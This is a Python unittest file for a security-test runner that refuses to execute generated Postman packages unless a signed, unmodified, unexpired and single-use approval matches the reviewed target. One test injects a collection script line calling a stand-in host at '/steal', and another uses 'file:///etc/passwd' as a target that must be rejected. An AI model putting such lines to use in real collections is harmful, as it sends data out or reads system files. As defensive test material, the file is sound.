"""Signed target/package approvals and fail-closed runner tests."""
from copy import deepcopy
from datetime import datetime, timedelta, timezone
import json
from pathlib import Path
import sys
import tempfile
import unittest
from unittest.mock import patch

from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))
from execution_approval import (
    ApprovalError, build_request, canonical_origin, sign_request, verify,
    package_fingerprint,
)
from run_security_tests import ExecutionError, execute, inspect_package
from generate_postman import generate, write_package
from plan_applicability import parse_yaml


class SignedApprovalTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        profile = parse_yaml(ROOT / "examples/security-profile.example.yaml")
        profile["target"].update(authorization_confirmed=True, isolated_environment=True)
        for group in ("actors", "resources"):
            for fixture in profile[group].values():
                fixture["fixture_status"] = "verified"
        cls.generated = generate(
            parse_yaml(ROOT / "examples/openapi/orders.yaml"), profile, ROOT
        )

    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name)
        self.package = self.root / "package"
        generated = deepcopy(self.generated)
        values = {
            "base_url": "https://api.example.test",
            "actor_owner_token": "synthetic-owner",
            "actor_non_owner_token": "synthetic-peer",
            "fixture_owner_resource_id": "test-order",
            "canary_owner_resource": "synthetic-canary",
        }
        for value in generated["security.environment.json"]["values"]:
            value["value"] = values[value["key"]]
        write_package(generated, self.package)
        self.private = Ed25519PrivateKey.generate()
        self.private_pem = self.private.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.PKCS8,
            encryption_algorithm=serialization.NoEncryption()
        )
        self.public_pem = self.private.public_key().public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo
        )
        self.profile = self.root / "reviewed-profile.yaml"
        self.profile.write_text(
            (ROOT / "examples/security-profile.example.yaml").read_text()
            .replace("https://example.invalid", "https://api.example.test"),
            encoding="utf-8"
        )
        self.spec = ROOT / "examples/openapi/orders.yaml"
        reviewed = parse_yaml(self.profile)
        reviewed["target"]["authorization_confirmed"] = True
        reviewed["target"]["isolated_environment"] = True
        for group in ("actors", "resources"):
            for fixture in reviewed[group].values():
                fixture["fixture_status"] = "verified"
        self.profile.write_text(__import__("yaml").safe_dump(reviewed), encoding="utf-8")
        self.approval = sign_request(build_request(self.package, self.profile, self.spec), self.private_pem)
        self.nonce_store = self.root / "trusted-nonce-store"
        self.nonce_store.mkdir(mode=0o700)

    def test_valid_signed_package_and_origin(self):
        result = verify(self.package, self.profile, self.spec, self.approval, self.public_pem)
        self.assertEqual("https://api.example.test:443", result["target_origin"])
        self.assertEqual(set(package_fingerprint(self.package)),
                         set(result["package_hashes"]))

    def test_forged_signature_and_wrong_key_rejected(self):
        bad = deepcopy(self.approval)
        bad["request"]["target_origin"] = "https://other.example:443"
        with self.assertRaises(ApprovalError):
            verify(self.package, self.profile, self.spec, bad, self.public_pem)
        other = Ed25519PrivateKey.generate().public_key().public_bytes(
            serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo
        )
        with self.assertRaises(ApprovalError):
            verify(self.package, self.profile, self.spec, self.approval, other)

    def test_profile_target_mismatch_rejected(self):
        mismatched = self.root / "mismatched.yaml"
        mismatched.write_text(
            self.profile.read_text().replace("https://api.example.test", "https://wrong.example.test")
        )
        with self.assertRaisesRegex(ApprovalError, "profile target differs"):
            build_request(self.package, mismatched, self.spec)

    def test_unready_signed_profile_is_rejected(self):
        blocked = parse_yaml(self.profile)
        blocked["target"]["authorization_confirmed"] = False
        self.profile.write_text(__import__("yaml").safe_dump(blocked))
        with self.assertRaisesRegex(ApprovalError, "ready read profile"):
            build_request(self.package, self.profile, self.spec)
        with self.assertRaises(ApprovalError):
            verify(self.package, self.profile, self.spec, self.approval, self.public_pem)

    def test_shared_reader_requires_matching_package_and_distinct_credentials(self):
        profile = parse_yaml(ROOT / "examples/security-profile-tenant.example.yaml")
        spec = ROOT / "examples/openapi/orders-tenant.yaml"
        profile["target"].update(authorization_confirmed=True, isolated_environment=True)
        for group in ("actors", "resources"):
            for fixture in profile[group].values():
                fixture["fixture_status"] = "verified"
        profile["bindings"][0]["shared_reader"] = "same_tenant_peer"
        self.profile.write_text(json.dumps(profile))
        package = self.root / "shared"
        pkg = generate(parse_yaml(spec), profile, ROOT)
        for entry in pkg["security.environment.json"]["values"]:
            entry["value"] = profile["target"]["base_url"] if entry["key"] == "base_url" else entry["key"]
        write_package(pkg, package)
        inspect_package(package)
        request = build_request(package, self.profile, spec)
        self.assertEqual(4, request["review_summary"]["declared_assertion_count"])
        self.assertIn("Shared reader", request["review_summary"]["requests"][2]["purpose"])
        verify(package, self.profile, spec, sign_request(request, self.private_pem), self.public_pem)
        collection = package / "security.collection.json"
        original = collection.read_bytes()
        changed = json.loads(original)
        changed["item"][0]["item"][2]["request"]["url"] += "/other"
        collection.write_text(json.dumps(changed), encoding="utf-8")
        with self.assertRaisesRegex(ApprovalError, "differs from the reviewed profile"):
            build_request(package, self.profile, spec)
        collection.write_bytes(original)
        del profile["bindings"][0]["shared_reader"]
        self.profile.write_text(json.dumps(profile))
        with self.assertRaises(ApprovalError):
            build_request(package, self.profile, spec)
        env = package / "security.environment.json"
        environment = json.loads(env.read_text(encoding="utf-8"))
        peer = next(v for v in environment["values"] if v["key"] == "actor_same_tenant_peer_token")
        for duplicate in ("actor_owner_token", " actor_foreign_tenant_user_token "):
            peer["value"] = duplicate
            env.write_text(json.dumps(environment), encoding="utf-8")
            with self.assertRaisesRegex(ExecutionError, "distinct actor tokens"):
                inspect_package(package)

    def test_review_summary_contains_methods_paths_and_count(self):
        summary = self.approval["request"]["review_summary"]
        self.assertEqual(2, len(summary["requests"]))
        self.assertGreaterEqual(summary["declared_assertion_count"], 3)

    def test_package_mutation_and_expiration_rejected(self):
        env = self.package / "security.environment.json"
        env.write_text(env.read_text() + " ", encoding="utf-8")
        with self.assertRaisesRegex(ApprovalError, "modified"):
            verify(self.package, self.profile, self.spec, self.approval, self.public_pem)
        env.write_text(env.read_text()[:-1], encoding="utf-8")
        future = datetime.now(timezone.utc) + timedelta(days=2)
        with self.assertRaisesRegex(ApprovalError, "expired"):
            verify(self.package, self.profile, self.spec, self.approval, self.public_pem, now=future)

    def test_runner_requires_signed_approval_before_cli(self):
        with patch("run_security_tests.subprocess.run") as cli:
            with self.assertRaisesRegex(ExecutionError, "Independent execution approval"):
                execute(self.package, self.root / "report")
            with self.assertRaisesRegex(ExecutionError, "Demo mode allows only"):
                execute(self.package, self.root / "report", demo_local=True)
            cli.assert_not_called()

    def test_signed_runner_denies_modified_package_before_cli(self):
        signed = self.root / "approval.json"
        signed.write_text(json.dumps(self.approval), encoding="utf-8")
        pub = self.root / "public.pem"
        pub.write_bytes(self.public_pem)
        with patch("run_security_tests.subprocess.run") as cli:
            with self.assertRaises(ExecutionError):
                execute(self.package, self.root / "report", approval=signed)
            cli.assert_not_called()
        package_collection = self.package / "security.collection.json"
        package_collection.write_text(package_collection.read_text() + " ")
        with patch("run_security_tests.subprocess.run") as cli:
            with self.assertRaisesRegex(ExecutionError, "mismatched"):
                execute(self.package, self.root / "report",
                        approval=signed, trusted_public_key=pub,
                        reviewed_profile=self.profile, spec=self.spec,
                        nonce_store=self.nonce_store)
            cli.assert_not_called()

    def test_demo_local_rejects_collection_script_injection(self):
        generated = deepcopy(self.generated)
        for value in generated["security.environment.json"]["values"]:
            values = {
                "base_url": "http://127.0.0.1:8765",
                "actor_owner_token": "demo-owner-token",
                "actor_non_owner_token": "demo-peer-token",
                "fixture_owner_resource_id": "order-1001",
                "canary_owner_resource": "DEMO-OWNER-CANARY-DO-NOT-SHARE",
            }
            value["value"] = values[value["key"]]
        injected = self.root / "demo-injected"
        write_package(generated, injected)
        collection_path = injected / "security.collection.json"
        collection = json.loads(collection_path.read_text())
        collection["item"][0]["item"][0]["event"][0]["script"]["exec"].append(
            "pm.sendRequest('https://other.example/steal');"
        )
        collection_path.write_text(json.dumps(collection))
        with patch("run_security_tests.subprocess.run") as cli:
            with self.assertRaisesRegex(ExecutionError, "unmodified trusted"):
                execute(injected, self.root / "result", demo_local=True)
            cli.assert_not_called()

    def test_valid_signed_runner_invokes_cli_once(self):
        import subprocess
        signed = self.root / "approval.json"
        signed.write_text(json.dumps(self.approval), encoding="utf-8")
        public = self.root / "trusted-public.pem"
        public.write_bytes(self.public_pem)

        def fake_cli(command, **kwargs):
            junit = Path(command[command.index("--reporter-junit-export") + 1])
            junit.write_text('<testsuite><testcase name="owner"/><testcase name="peer"/></testsuite>')
            return subprocess.CompletedProcess(command, 0, stdout=b"secret", stderr=b"")

        with patch("run_security_tests.subprocess.run", side_effect=fake_cli) as cli:
            status, report = execute(self.package, self.root / "signed-results",
                                     approval=signed, trusted_public_key=public,
                                     reviewed_profile=self.profile, spec=self.spec,
                        nonce_store=self.nonce_store)
            self.assertEqual(1, cli.call_count)
        self.assertEqual(0, status)
        self.assertEqual("passed", report["execution_status"])
        self.assertNotIn("secret", json.dumps(report))

    def test_signed_approval_is_single_use(self):
        import subprocess
        signed = self.root / "single-use.json"
        signed.write_text(json.dumps(self.approval), encoding="utf-8")
        pub = self.root / "single-use-public.pem"
        pub.write_bytes(self.public_pem)

        def fake_cli(command, **kwargs):
            junit = Path(command[command.index("--reporter-junit-export") + 1])
            junit.write_text('<testsuite><testcase name="ok"/></testsuite>')
            return subprocess.CompletedProcess(command, 0)

        with patch("run_security_tests.subprocess.run", side_effect=fake_cli) as cli:
            status, _ = execute(self.package, self.root / "first-use",
                                approval=signed, trusted_public_key=pub,
                                reviewed_profile=self.profile, spec=self.spec,
                                nonce_store=self.nonce_store)
            self.assertEqual(0, status)
            with self.assertRaisesRegex(ExecutionError, "mismatched"):
                execute(self.package, self.root / "replay",
                        approval=signed, trusted_public_key=pub,
                        reviewed_profile=self.profile, spec=self.spec,
                        nonce_store=self.nonce_store)
            self.assertEqual(1, cli.call_count)

    def test_profile_change_invalidates_signature(self):
        changed = self.profile.read_text() + "\n# modified after approval\n"
        self.profile.write_text(changed)
        with self.assertRaisesRegex(ApprovalError, "profile was modified"):
            verify(self.package, self.profile, self.spec, self.approval, self.public_pem)

    def test_out_of_scope_collection_is_not_approvable(self):
        collection_file = self.package / "security.collection.json"
        data = json.loads(collection_file.read_text())
        data["item"][0]["item"][1]["request"]["method"] = "POST"
        collection_file.write_text(json.dumps(data))
        with self.assertRaisesRegex(ApprovalError, "Out-of-scope request"):
            build_request(self.package, self.profile, self.spec)

    def test_phase10_get_variants_support_signed_ready_approval(self):
        for suffix in ("query", "tenant"):
            with self.subTest(suffix=suffix):
                spec_path = ROOT / "examples/openapi" / ("orders-" + suffix + ".yaml")
                spec = parse_yaml(spec_path)
                profile = parse_yaml(
                    ROOT / "examples" / ("security-profile-" + suffix + ".example.yaml")
                )
                profile["target"].update(
                    base_url="https://api.example.test",
                    authorization_confirmed=True, isolated_environment=True,
                )
                for group in ("actors", "resources"):
                    for entry in profile[group].values():
                        entry["fixture_status"] = "verified"
                pkg = generate(spec, profile, ROOT)
                self.assertEqual(1, pkg["coverage-manifest.json"]["generated_scenarios"])
                runtime = {
                    "base_url": "https://api.example.test",
                    "actor_owner_token": "synthetic-owner",
                    "actor_non_owner_token": "synthetic-peer",
                    "fixture_owner_resource_id": "synthetic-id",
                    "canary_owner_resource": "synthetic-canary",
                    "actor_foreign_tenant_user_token": "synthetic-foreign",
                    "fixture_tenant_resource_id": "synthetic-id",
                    "canary_tenant_resource": "synthetic-canary",
                }
                for entry in pkg["security.environment.json"]["values"]:
                    entry["value"] = runtime[entry["key"]]
                folder = self.root / ("package-" + suffix)
                write_package(pkg, folder)
                profile_file = self.root / ("review-" + suffix + ".yaml")
                profile_file.write_text(__import__("yaml").safe_dump(profile))
                request = build_request(folder, profile_file, spec_path)
                signed = sign_request(request, self.private_pem)
                validated = verify(folder, profile_file, spec_path, signed, self.public_pem)
                self.assertEqual(request["review_summary"], validated["review_summary"])
                self.assertEqual(2, len(validated["review_summary"]["requests"]))

    def test_noncanonical_target_rejected(self):
        for bad in ("http://user:pass@example.com", "https://example.com/path",
                    "https://example.com/?a=1", "file:///etc/passwd"):
            with self.subTest(target=bad), self.assertRaises(ApprovalError):
                canonical_origin(bad)


if __name__ == "__main__":
    unittest.main()
